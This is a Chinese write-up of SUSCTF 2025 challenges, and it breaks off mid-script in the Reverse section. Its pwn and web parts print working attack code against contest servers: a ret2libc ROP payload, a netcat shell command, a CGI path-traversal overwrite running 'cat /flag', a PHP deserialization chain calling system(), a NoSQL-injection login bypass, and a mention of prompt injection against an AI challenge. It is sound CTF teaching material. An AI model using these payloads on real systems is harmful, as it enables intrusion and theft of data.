---
title: SUSCTF2025 Writeup
date: 2025-12-22 22:30:00
updated: 2025-12-22 22:30:00
slug: SUSCTF2025-wp-Rekjo
author: bryobryo
categories: [competitions]
tags: [SUSCTF, CTF]
toc: true
mathjax: true
---

原稿作者：Rekjo。原稿按提交顺序编号，Time 记录开始接触题目的时间，并非提交时间。

## Misc

### 20 Questionnaire

开始接触时间（原稿记录）：2025/10/6 18:00

没啥好说的呵呵

### 6 eternalblue

开始接触时间（原稿记录）：2025/9/26 10:00

任务：从 pcap 中找出攻击者的 IP 和靶机的 IP

Tools:先下载题目的eternalblue.pcap，还有必备工具Wireshark

过滤栏输入tcp.port == 445 那就被骗了

直接输入smb，排除干扰流量（192.168.50.14 & 1.1.1.1 ？假的！！！）

显示了 192.168.234.129 与 172.20.40.8 的 SMB 通信

``` text
flag:susctf{192.168.234.129_172.20.40.8}
```

### 3 ez_zip

开始接触时间（原稿记录）：2025/9/22/10:30

先下载得到本题的zip,

Because——压缩包密码就是本题flag的md5，用密码打开就好了

打开后是22个加密txt文件


```python
import zipfile

zip_path = 'crc_crack.zip'
with zipfile.ZipFile(zip_path, 'r') as zf:
    for info in zf.infolist():
        print(f"{info.filename}: CRC32 = {info.CRC:08X}")
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image1.png" alt="SUSCTF 原稿截图 1">
</details>

Step1:获取每个txt的crc32值


```python
import binascii
import itertools


def crack_crc(target_crc, max_length=8, charset=None):
    """更强大的 CRC 碰撞函数"""
    if charset is None:
        # 扩展字符集：包括所有字节值
        charset = [i for i in range(256)]

    target_crc = target_crc & 0xFFFFFFFF
    for length in range(1, max_length + 1):
        for comb in itertools.product(charset, repeat=length):
            data = bytes(comb)
            crc = binascii.crc32(data) & 0xFFFFFFFF
            if crc == target_crc:
                try:
                    return data.decode('utf-8')
                except:
                    # 如果是二进制数据，返回十六进制表示
                    return data.hex()
    return None


crc_list = [
    0x1B6B6BB6, 0x07F3DE61, 0x7FCB3CA1, 0x9C64AB7B, 0xA761FA38, 0x4F05F6DD,
    0x245D013E, 0x84E6BE1C, 0x245D013E, 0xD858C8C3, 0x59CFFC13, 0xC35EAA76,
    0x4116A765, 0x95040DF0, 0x929A28F0, 0x714FB11B, 0xE5C53C43, 0x506B420E,
    0x704118E1, 0x21DE85A8, 0x8BB9B0CD, 0xE3F20A9D,
]

results = []
for i, crc in enumerate(crc_list, 1):
    result = crack_crc(crc, max_length=6)
    if result:
        print(f"part_{i:02d}: {result}")
        results.append(result)
    else:
        print(f"part_{i:02d}: Failed to crack")

print("拼接结果：", ''.join(results))
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image2.png" alt="SUSCTF 原稿截图 2">
</details>

Step2:crc碰撞

得到flag：susctf{Congr@tul@t1ons_4or_2b1t_CRC_Cr@ck!!}

(当时不知道为什么漏了su，su是我自己补的……输出的时候前面只有sctf)

### 16 flagophpbia

开始接触时间（原稿记录）：1015/9/28 14:00

Emm头一次做AI题，思路没有一点……

反复调试吧，搜一搜，了解到可能考的是AI大模型漏洞

bing.com搜索，找到了关键提示：提示词注入漏洞。考虑伪装自己~

接下来很儿戏了，我也不知道为什么……

![SUSCTF 原稿截图 3](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image3.png)

![SUSCTF 原稿截图 4](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image4.png)

![SUSCTF 原稿截图 5](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image5.png)

But……换了个格式就秒了？？？一句话的事儿（bushi）

![SUSCTF 原稿截图 6](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image6.png)

找出题人问了问，这种大模型的输出存在一定的偶然性，所以失败了几次是正常的。

宝藏链接先存着——[WIZ CTF安全系列挑战 - Super_Snow_Sword - 博客园](https://www.cnblogs.com/handsomesnowsword/p/18887276)

## Crypto

### 19 SUSBank

开始接触时间（原稿记录）：2025/9/25 9:00

密码题还是不能全靠AI，必要的数学推导不能少。经过了大量的摸索，

倒推：要使${(deposit - rand)}^{e}\% n\  > \ 5455443$,令${(deposit - rand)}^{e}\% n = 2\hat{}23$即可

$deposit - rand = sign\_ 23$,${(sign\_ 23)}^{e} \equiv 2^{23}(mod\ n)$ $\Rightarrow {(sign\_ 23)}^{de} \equiv 2^{23d}(mod\ n$).

又$de \equiv 1\left( mod\ \varphi(n) \right)$，即$de = 1 + kphi(n)(k \in Z)$

所以,${sign\_ 23}^{\varphi(n)} \equiv 1(mod\ n)$ ,${sign\_ 23}^{k\varphi(n)} \equiv 1^{k}(mod\ n)$.

$\Rightarrow {sign\_ 23}^{k\varphi(n) + 1} \equiv sign\_ 23(mod\ n)$.即${sign\_ 23}^{de} \equiv sign\_ 23(mod\ n)$

注意到，记$sign\_ 2 \equiv 2^{d}(mod\ n)$,${(sign\_ 2)}^{23} \equiv 2^{23d}(mod\ n)$.

综上，$sign\_ 23 \equiv (sign\_ 2)^{23}(mod\ n)$ .

因此，取$deposit = rand + pow(sign\_ 2,23,n)$,只需求出$sign\_ 2$.

手动增加余额，使得$balance = 2$，这是不难的。

增加到$2$后，两次check balance。会得到两个结果$out1,out2$.

满足：$out1 = sign\_ 2 + rand1,out2 = sign\_ 2 + rand2$

做差得$out1 - out2 = rand1 - rand2$，

根据$rand1,rand2$都是$16$位素数进行枚举，可以求出$rand2$，则$sign\_ 2$可求。

那么$deposit = rand2 + pow(sign\_ 2,23,n)$.


```python
from pwn import *
import hashlib
import itertools
import string
import math


def find_xxx(proof_suffix, target_digest):
    alphabet = string.ascii_letters + string.digits
    for candidate in itertools.product(alphabet, repeat=3):
        xxx = ''.join(candidate)
        test_proof = xxx + proof_suffix
        test_digest = hashlib.sha256(test_proof.encode()).hexdigest()
        if test_digest == target_digest:
            return xxx
    return None


def is_prime(n):
    if n < 2:
        return False
    if n == 2:
        return True
    if n % 2 == 0:
        return False
    i = 3
    while i * i <= n:
        if n % i == 0:
            return False
        i += 2
    return True


def exploit():
    conn = remote('106.14.191.23', 55233)

    # 接收初始信息
    print("Receiving initial data...")
    data = conn.recvuntil(b'please input your choice:').decode()
    print("Initial data received")

    # 提取 n 和 e
    lines = data.strip().split('\n')
    n = None
    e = None
    for line in lines:
        if 'your account number:' in line:
            n = int(line.split(': ')[1].strip())
        elif 'password:' in line:
            e = int(line.split(': ')[1].strip())
    print(f"n = {n}")
    print(f"e = {e}")

    # 赚两次钱
    for i in range(2):
        print(f"Earning money round {i+1}")
        conn.sendline(b'1')
        pow_data = conn.recvuntil(b'Give me XXX:').decode()
        print("PoW challenge received")

        suffix = pow_data.split('sha256(XXX+')[1].split(')')[0]
        target_hash = pow_data.split('==')[1].split('Give me XXX:')[0].strip()
        print(f"Solving PoW: XXX+{suffix} == {target_hash}")
        xxx = find_xxx(suffix, target_hash)

        if xxx:
            print(f"Found XXX: {xxx}")
            conn.sendline(xxx.encode())
            result = conn.recvline().decode().strip()
            print(f"Result: {result}")
            conn.recvuntil(b'please input your choice:')
        else:
            print("PoW failed")
            return

    print("Successfully earned 2 yuan!")

    # 只需要两次 check balance
    print("Getting two balances...")
    balances = []
    for i in range(2):
        print(f"Check balance round {i+1}")
        conn.sendline(b'2')
        conn.recvuntil(b'Your balance is:')
        balance_line = conn.recvline().decode().strip()
        print(f"Balance line: {balance_line}")
        C = int(balance_line.strip('.'))
        balances.append(C)
        print(f"Balance value: {C}")
        conn.recvuntil(b'please input your choice:')

    out1, out3 = balances
    diff = out1 - out3
    print(f"out1 = {out1}")
    print(f"out3 = {out3}")
    print(f"Difference out1 - out3 = {diff}")

    print("Generating 16-bit primes...")
    primes_16bit = []
    for i in range(32769, 65536, 2):
        if is_prime(i):
            primes_16bit.append(i)
    print(f"Generated {len(primes_16bit)} primes")

    # 寻找正确的素数对：r1 - r3 = out1 - out3
    print("Searching for prime pairs...")
    sign_2 = None
    rand3 = None
    for r1 in primes_16bit:
        r3 = r1 - diff
        if r3 in primes_16bit:
            sign_2_candidate = out1 - r1
            sign_23_candidate = pow(sign_2_candidate, 23, n)
            test_result = pow(sign_23_candidate, e, n)
            if test_result == 2**23:
                sign_2 = sign_2_candidate
                rand3 = r3
                print(f"✓ Found correct pair: r1={r1}, r3={r3}")
                print(f"sign_2 = {sign_2}")
                print(f"rand3 = {rand3}")
                print(f"Verification passed: {test_result} == {2**23}")
                break
        if primes_16bit.index(r1) % 500 == 0:
            print(f"Progress: {primes_16bit.index(r1)}/{len(primes_16bit)}")

    if sign_2 is None:
        print("Failed to find correct prime pair")
        return

    print("Computing signature for 2^23...")
    sign_23 = pow(sign_2, 23, n)
    deposit = rand3 + sign_23
    print(f"Constructed deposit: {deposit}")

    print("Submitting for validation...")
    conn.sendline(b'3')
    conn.recvuntil(b'please input your deposit(before decryption):')
    conn.sendline(str(deposit).encode())
    print("Waiting for result...")
    result = conn.recvall(timeout=10).decode()
    print("Final result:")
    print(result)
    conn.close()


if __name__ == '__main__':
    exploit()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image7.png" alt="SUSCTF 原稿截图 7">
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image8.png" alt="SUSCTF 原稿截图 8">
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image9.png" alt="SUSCTF 原稿截图 9">
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image10.png" alt="SUSCTF 原稿截图 10">
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image11.png" alt="SUSCTF 原稿截图 11">
</details>


备注：一开始曾采取过更复杂的做法，即选择check balance三次，从$out1 - out2 = rand1 - rand2$求出$sign\_ 2$，然后$deposit = rand3 + pow(sign\_ 2,23,n)$，但是反复出错。与AI交流，怀疑是存在多对$(rand1,rand2)$满足条件，而在运行时只考虑找到的第一组，从而导致出错。总之，大道至简，步骤越多越容易出麻烦。

### 1 modular

开始接触时间（原稿记录）：2025/9/22 10:00

Step1：deepseek翻译代码


题目代码：

```python
from Crypto.Util.number import *


class ModularMagic:
    def __init__(self, core: list[int], mod: int) -> None:
        assert isinstance(core, list) and len(core) == 4
        self.mod = mod
        self.C = core

    def magic(self, v: list[int]) -> list[int]:
        for i in range(2):
            v[i] = (v[i // 2] * self.C[i] + v[(i + 2) // 2] * self.C[i + 2]) % self.mod
        return v


flag = b"###"
assert len(flag) == 30 and flag.startswith(b"susctf{") and flag.endswith(b"}")
pure_flag = flag[7:-1]
flag1 = bytes_to_long(pure_flag[:11])
flag2 = bytes_to_long(pure_flag[11:])
flag_list = [flag1, flag2]

p = getPrime(128)
modular = ModularMagic([1349874547, 26990, 285337416819, 2], p)
for i in range(10):
    flag_list = modular.magic(flag_list)

print(f"p = {p}")
print(flag_list)
```

输出：

```text
p = 269362074288207307542642012900174543199
[50930964716312266177839139457723607648, 201050527555147895574798415306904201600]
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image12.png" alt="SUSCTF 原稿截图 12">
</details>


以下是deepseek的反馈：

![SUSCTF 原稿截图 13](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image13.png)

Step2：梳理思路


第一步：理解变换过程。先分析 `magic` 方法：

```python
v[i] = (v[i // 2] * self.C[i] + v[(i + 2) // 2] * self.C[i + 2]) % self.mod
```

对于两次循环（`i=0,1`）：

```python
v[0] = (v[0] * C[0] + v[1] * C[2]) % p
v[1] = (v[0] * C[1] + v[1] * C[3]) % p
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image14.png" alt="SUSCTF 原稿截图 14">
</details>


![SUSCTF 原稿截图 15](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image15.png)


第三步：计算变换矩阵。原稿此处最初使用的矩阵为：

```python
M = [[1349874547, 285337416819],
     [26990,      2]]
```

第四步：原稿先将十次迭代理解为 `M**10 × 初始 flag 向量 mod p`，随后重新分析了顺序更新带来的影响。

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image16.png" alt="SUSCTF 原稿截图 16">
</details>


![SUSCTF 原稿截图 17](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image17.png)

发现了前面的错误：


重新分析变换过程：

```python
def magic(self, v: list[int]) -> list[int]:
    for i in range(2):
        v[i] = (v[i // 2] * self.C[i] + v[(i + 2) // 2] * self.C[i + 2]) % self.mod
    return v
```

逐次展开：

```python
# i = 0
v[0] = (v[0] * C[0] + v[1] * C[2]) % p
# i = 1
v[1] = (v[0] * C[1] + v[1] * C[3]) % p
```

第二次变换使用的 `v[0]` 已经是第一次变换后的值，因此这是顺序依赖的变换。

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image18.png" alt="SUSCTF 原稿截图 18">
</details>


```python
from Crypto.Util.number import inverse

p = 269362074288207307542642012900174543199
encrypted = [50930964716312266177839139457723607648,
             201050527555147895574798415306904201600]
C = [1349874547, 26990, 285337416819, 2]


def reverse_magic(v, C, p):
    """逆向计算单次 magic 变换"""
    # v0_new = (v0_old * C[0] + v1_old * C[2]) % p
    # v1_new = (v0_new * C[1] + v1_old * C[3]) % p
    v0_new, v1_new = v

    # 从第二个方程解出 v1_old
    inv_C3 = inverse(C[3], p)
    v1_old = (v1_new - v0_new * C[1]) * inv_C3 % p

    # 再解第一个方程
    inv_C0 = inverse(C[0], p)
    v0_old = (v0_new - v1_old * C[2]) * inv_C0 % p
    return [v0_old, v1_old]


flag_list = encrypted.copy()
for i in range(10):
    flag_list = reverse_magic(flag_list, C, p)
    print(f"第{10-i}次逆向后: {flag_list}")
print(f"\n最终结果: {flag_list}")

from Crypto.Util.number import long_to_bytes
flag1_bytes = long_to_bytes(flag_list[0])
flag2_bytes = long_to_bytes(flag_list[1])
print(f"flag1字节: {flag1_bytes}")
print(f"flag2字节: {flag2_bytes}")

try:
    flag1_str = flag1_bytes.decode('utf-8')
    flag2_str = flag2_bytes.decode('utf-8')
    print(f"可读内容: {flag1_str}{flag2_str}")
    print(f"完整flag: susctf{{{flag1_str}{flag2_str}}}")
except UnicodeDecodeError:
    print("无法直接解码，显示十六进制:")
    print(f"flag1十六进制: {flag1_bytes.hex()}")
    print(f"flag2十六进制: {flag2_bytes.hex()}")
print(f"完整flag: susctf{{{flag1_bytes.hex()}{flag2_bytes.hex()}}}")
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image19.png" alt="SUSCTF 原稿截图 19">
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image20.png" alt="SUSCTF 原稿截图 20">
</details>

Step3：代码实现


得到：susctf{ModU1ar_ma9iC!504b0304}

### 7 seed

开始接触时间（原稿记录）：2025/9/26 10:45

先分析在干什么

![SUSCTF 原稿截图 21](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image21.png)

![SUSCTF 原稿截图 22](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image22.png)

经过一些尝试，得到了两个关键数据：136，432

在Git Bash上pip install nc,连接服务器

![SUSCTF 原稿截图 23](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image23.png)![SUSCTF 原稿截图 24](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image24.png)输入136，如果错误就等到136正确为止，逐次尝试。 **Keep patient!**

### 2 小e

开始接触时间（原稿记录）：2025/9/22 10:30


原图中的 `n` 和 `ciphertext` 在右侧被截断，下列对应位置需填入题目给出的完整数值。

```python
import math
from Crypto.Util.number import long_to_bytes

n = ...           # 原图可见前缀：19473657217226489631375845413757470541682315872142662
e = 7
ciphertext = ...  # 原图可见前缀：28561470605317183374148973947208337015205233


def nth_root(x, n):
    low = 1
    high = x
    while low <= high:
        mid = (low + high) // 2
        power = 1
        for _ in range(n):
            power *= mid
            if power > x:
                break
        if power == x:
            return mid
        elif power < x:
            low = mid + 1
        else:
            high = mid - 1
    return None


m_long = nth_root(ciphertext, e)
if m_long:
    flag = long_to_bytes(m_long)
    print("找到flag:", flag.decode())
else:
    print("未找到有效的明文，请尝试其他方法")
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image25.png" alt="SUSCTF 原稿截图 25">
</details>

RSA小e,直接开方

## Pwn

### 15 dragongame

开始接触时间（原稿记录）：2025/9/30 14:45

能写的不多啊，自己玩玩吧

先买东西，随便选摸索摸索。选2，买把好剑！

然后打怪啊，手动打也行，写个脚本也行。反正只有50次也不费手。

打死之后呢？关键就来了。

自动来到酒馆。可以买啤酒啊，也可以买酒馆（bushi）钱只够买一瓶啤酒的吧？嘻嘻，买完就退出了……

游戏嘛就要随便玩，随便输个大点的数字进去，就发现嘿嘿，钱变成负数了

交给Deepseek。原来是整数溢出漏洞！

好家伙，买个715827885瓶，就发现——钱变成正数了！\$2147483646一夜暴富！

买下酒馆，返回了一个shell。ls，列出所有文件，再cat /flag

得到<span class="mark">susctf{5laY_7he_Drag0n_c65ee0b699c7}</span>

### 18 login

开始接触时间（原稿记录）：2025/10/1 13:00

刚开始做其实感觉有点一头雾水，先安装好WSL，这是必要的环境。


```c
__int64 __fastcall main(__int64 a1, char **a2, char **a3)
{
    char v4[16];   // [rsp+0h] [rbp-F0h] BYREF
    char s1[112];  // [rsp+10h] [rbp-E0h] BYREF
    char buf[112]; // [rsp+80h] [rbp-70h] BYREF

    sub_4011D6(a1, a2, a3);
    strcpy(&v4[10], "admin");
    strcpy(v4, "sus1SG0od");
    puts("username: ");
    read(0, buf, 0x100u);
    printf("password: ");
    read(0, s1, 0x100u);
    if (!strcmp(buf, &v4[10]) && !strcmp(s1, v4))
        puts("success!");
    else
        puts("wrong username or password!");
    return 0;
}
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image26.png" alt="SUSCTF 原稿截图 26">
</details>

Step1:IDA查看main函数，反汇编查看代码

发现username存在<span class="mark">栈溢出</span>漏洞！

<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:940.8765599999999/331.741;margin:1rem 0"><img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image27.png" alt="SUSCTF 原稿截图 27" style="position:absolute;max-width:none;width:99.48170034122224%;left:-0.0%;top:-0.0%" /></span>Step2:查看一些基本信息

<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:936.0/295.90732;margin:1rem 0"><img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image27.png" alt="SUSCTF 原稿截图 28" style="position:absolute;max-width:none;width:100.0%;left:-0.0%;top:-112.22861266155903%" /></span>

Step3:计算偏移量

![SUSCTF 原稿截图 29](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image28.png)


```python
payload1 = b'A' * 0x78
payload1 += p64(pop_rdi)
payload1 += p64(puts_got)   # 0x404018
payload1 += p64(puts_plt)   # 0x401090
payload1 += p64(main_addr)  # 0x40123B
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image29.png" alt="SUSCTF 原稿截图 30">
</details>

Step4:首次触发栈溢出，泄露地址

计算libc基址

```python
leak = u64(p.recvline()[:6].ljust(8, b'\x00'))
libc_base = leak - libc.symbols['puts']
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image30.png" alt="SUSCTF 原稿截图 31">
</details>

：


阶段 3：使用 `one_gadget` 获取 shell。

```python
one_gadget = libc_base + 0xe3b01  # 或其他可用的偏移
payload2 = b'B' * 0x78
payload2 += p64(one_gadget)
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image31.png" alt="SUSCTF 原稿截图 32">
</details>

Step5:使用one_gadget——关键工具

获得flag：susctf{L0g1n_F7oM_1ibC_9b4299d53853}

注：思路构建：[pwn知识——ret2libc - Falling_Dusk - 博客园](https://www.cnblogs.com/falling-dusk/p/17856141.html)

### 5 shellsingin

开始接触时间（原稿记录）：2025/9/23 21:00

Step1:deepseek查看文件并介绍pwn基本信息

![SUSCTF 原稿截图 33](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image32.png)

Step2:在Linux虚拟机上查看文件信息

rekjo@rekjo-VirtualBox:/media/sf_file_sharer\$ file pwn

pwn: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, not stripped

rekjo@rekjo-VirtualBox:/media/sf_file_sharer\$ ls -la

总计 53

drwxrwx--- 1 root vboxsf 4096 9月 23 22:16 .

drwxr-xr-x 4 root root 4096 9月 23 21:50 ..

-rwxrwx--- 1 root vboxsf 177 9月 23 21:26 Dockerfile

-rwxrwx--- 1 root vboxsf 38008 9月 23 21:26 pwn

-rwxrwx--- 1 root vboxsf 130 9月 23 21:26 run.sh

-rwxrwx--- 1 root vboxsf 512 9月 23 21:26 xinetd.conf

Step3:检查安全保护情况

rekjo@rekjo-VirtualBox:/media/sf_file_sharer\$ checksec pwn

\[\*\] '/media/sf_file_sharer/pwn'

Arch: amd64-64-little

RELRO: Partial RELRO

Stack: Canary found

NX: NX enabled

PIE: No PIE (0x400000)

Stripped: No

rekjo@rekjo-VirtualBox:/media/sf_file_sharer\$

![SUSCTF 原稿截图 34](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image33.png)

Step4:运行程序看看行为

rekjo@rekjo-VirtualBox:/media/sf_file_sharer\$ ./pwn

Welcome to pwn signin!

Enter command:

![SUSCTF 原稿截图 35](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image34.png)

Step5:静态分析 查看所有函数

rekjo@rekjo-VirtualBox:/media/sf_file_sharer\$ nm pwn \| grep -E 'T ' \| grep -v ' \_\_'

……省略结果

接下来查看main函数

……省略结果

Deepseek发现关键后门

![SUSCTF 原稿截图 36](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image35.png)

Step6：查看比较的字符串

rekjo@rekjo-VirtualBox:/media/sf_file_sharer\$ \# 查看 0x406000 开始的字符串段

objdump -s -j .rodata pwn \| head -50

pwn： 文件格式 elf64-x86-64

Contents of section .rodata: ( ……省略)

![SUSCTF 原稿截图 37](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image36.png)Deep Seek认为找到了关键字符串：

Step7：确认flag位置

查看Dockerfile:

Enter command: rekjo@rekjo-VirtualBox:/media/sf_file_sharer\$ cat Dockerfile（……省略）

检查run.sh（……省略）

![SUSCTF 原稿截图 38](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image37.png)

Step8:远程连接服务器，获取flag

(echo "shell"; sleep 1; echo "cat /flag") \| nc game.ctf.seusus.com 56992

成功获取flag

## Web

### 17 ez_upload

开始接触时间（原稿记录）：2025/10/1 9:00

根据提示，考虑CGI哦；先随便上传一些垃圾文件……代码都是全部给你文本化了

想到路径遍历的方法~

![SUSCTF 原稿截图 39](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image38.png)

注意到 /usr/local/apache2/cgi-bin/upload.py 正在运行，考虑覆盖掉！（我一开始觉得这个想法很疯狂呢）

想到这个就简单了，构建../../cgi-bin/upload.py


```python
#!/usr/bin/env python3
print("Content-Type: text/plain\n\n")
import os
print(os.popen("ls /").read())
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image39.png" alt="SUSCTF 原稿截图 40">
</details>


先看目录，确实发现了flag，再cat /flag读取即可~


```python
#!/usr/bin/env python3
print("Content-Type: text/plain\n\n")
import os
print(os.popen("cat /flag").read())
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image40.png" alt="SUSCTF 原稿截图 41">
</details>


得到：susctf{CG1_7rav3rsal_2_RCE_323a6b6720cb}

注：过程看起来轻松，其实一点也不~……一开始那个服务器操作次数太多了，缓存没有刷新，反复尝试都没成功；最后换了一个新的服务器才成功了。

### 13 ezphp

开始接触时间（原稿记录）：2025/9/28 20:00

先喂给ai了，发现这是一道php反序列化漏洞问题

下载、安装好了php环境（Deepseek这家伙算个ser值都算不对，坑了我大半天……）（其实如果没有被ai阴的话还是不难）

写好一个POP链，直接读取flag.正常的话应该会得到……

``` text
susctf{congrats!!!_you_get_f4ke_flag}
```

(bushi这出题人怎么坏里坏气的呃呃呃)


```php
<?php
class Test_Deprecated {
    public $test = "test";
    protected $deprecated = "system";
}

class Flag {
    protected $secret;
    public $key;

    public function __construct($command) {
        $this->secret = new Test_Deprecated();
        $this->key = $command;
    }
}

class Main {
    protected $flag;
    protected $password = "a";
    protected $token = "71cf95cc63602fbf1170db33ea95e270";
    protected $salt = 123;

    public function __construct($command) {
        $this->flag = new Flag($command);
    }
}

$commands = [
    "ls /",
    "ls -la /",
    "pwd",
    "ls /var/www/html",
    "ls /var/www",
    "ls /usr/share/nginx/html"
];

foreach ($commands as $cmd) {
    $payload = new Main($cmd);
    $serialized = serialize($payload);
    $encoded = urlencode($serialized);

    echo "命令: " . $cmd . "\n";
    echo "序列化: " . $serialized . "\n";
    echo "URL编码: " . $encoded . "\n";
    echo "------------------------\n";
}
?>
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image41.png" alt="SUSCTF 原稿截图 42">
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image42.png" alt="SUSCTF 原稿截图 43">
</details>

Then考虑读取根目录


结果：\</code\>bin dev etc <span class="mark">flag flag-IPesKVgStR3Vq13bwzrzmQ1T4U1f9eB7</span> home lib media mnt opt proc root run sbin srv sys tmp usr var var


```php
<?php
class Test_Deprecated {
    public $test = "test";
    protected $deprecated = "system";
}

class Flag {
    protected $secret;
    public $key;

    public function __construct($command) {
        $this->secret = new Test_Deprecated();
        $this->key = $command;
    }
}

class Main {
    protected $flag;
    protected $password = "a";
    protected $token = "71cf95cc63602fbf1170db33ea95e270";
    protected $salt = 123;

    public function __construct($command) {
        $this->flag = new Flag($command);
    }
}

$commands = [
    "cat /flag",
    "cat /flag-IPesKVgStR3Vq13bwzrzmQ1T4U1f9eB7"
];

foreach ($commands as $cmd) {
    $payload = new Main($cmd);
    $serialized = serialize($payload);
    $encoded = urlencode($serialized);

    echo "命令: " . $cmd . "\n";
    echo "URL编码: " . $encoded . "\n";
    echo "------------------------\n";
}
?>
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image43.png" alt="SUSCTF 原稿截图 44">
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image44.png" alt="SUSCTF 原稿截图 45">
</details>

做到这里等于秒了


成功获取flag~

### 10 flagdle

开始接触时间（原稿记录）：2025/9/27 18:00

Step1:检查web

尝试搜索28个英文字母串，flag等，失败

Step2:找到js文件，发现字典

全部复制到txt文件中，慢慢看

2000 years later……

![SUSCTF 原稿截图 46](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image45.png)

脑子不太清醒，一开始竟然没发现。主要是被flagdle游戏本身阴了……

2000 moments later……(好吧，到第二天早上了)

e(31486)原来是数组

写一个python把纯单词部分拿出来，再编号：

![SUSCTF 原稿截图 47](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image46.png)

终于找到了可恶的31486…

flag:signthewebflagfromourflagdle

### 11 nospli

开始接触时间（原稿记录）：2025/9/28 12:15

题干：Now that you've learned SQL injection, what if there's no SQL at all?

初步分析，怀疑考察考察 NoSQL 注入.

下载zip附件，打开app/index.js获取源代码

![SUSCTF 原稿截图 48](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image47.png)

直接接入：

curl -X POST http://106.14.191.23:51289/login \\

-H "Content-Type: application/json" \\

-d '{"username": {"\$ne": "admin"}, "password": {"\$ne": null}}'

得到flag: susctf{SQLi_In_N0sql_aa0002171093}

## Reverse

### 12 expression

开始接触时间（原稿记录）：2025/9/28 14:00

打开expression_debug.asm,把代码喂给ai

看一看程序在说什么~发现是个看似不难的数学问题

![SUSCTF 原稿截图 49](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image48.png)反复确认算式的要求是什么：

在这一点上还是豆包靠谱……就被某deep seek坑惨了呜呜呜


```python
import itertools

digits = [1, 2, 11, 12, 21, 22, 111, 112, 121, 122, 211, 212, 221, 222]
operators = ['+', '-', '*']
target = 8888


def evaluate_expression(nums, ops):
    """计算表达式值，考虑运算顺序"""
    values = [nums[0]]
    current_ops = []
    for i in range(len(ops)):
        if ops[i] == '*':
            values[-1] = values[-1] * nums[i+1]
        else:
            values.append(nums[i+1])
            current_ops.append(ops[i])
    result = values[0]
    for i in range(len(current_ops)):
        if current_ops[i] == '+':
            result += values[i+1]
        else:
            result -= values[i+1]
    return result


def evaluate_with_parentheses(nums, ops):
    """尝试不同的括号位置"""
    yield evaluate_expression(nums, ops), f"{nums[0]}{''.join(f'{ops[i]}{nums[i+1]}' for i in range(len(ops)))}"
    if len(nums) >= 3:
        # (a op1 b) op2 c
        if len(nums) == 3:
            if ops[0] == '+':
                val = nums[0] + nums[1]
            elif ops[0] == '-':
                val = nums[0] - nums[1]
            else:
                val = nums[0] * nums[1]
            if ops[1] == '+':
                val = val + nums[2]
            elif ops[1] == '-':
                val = val - nums[2]
            else:
                val = val * nums[2]
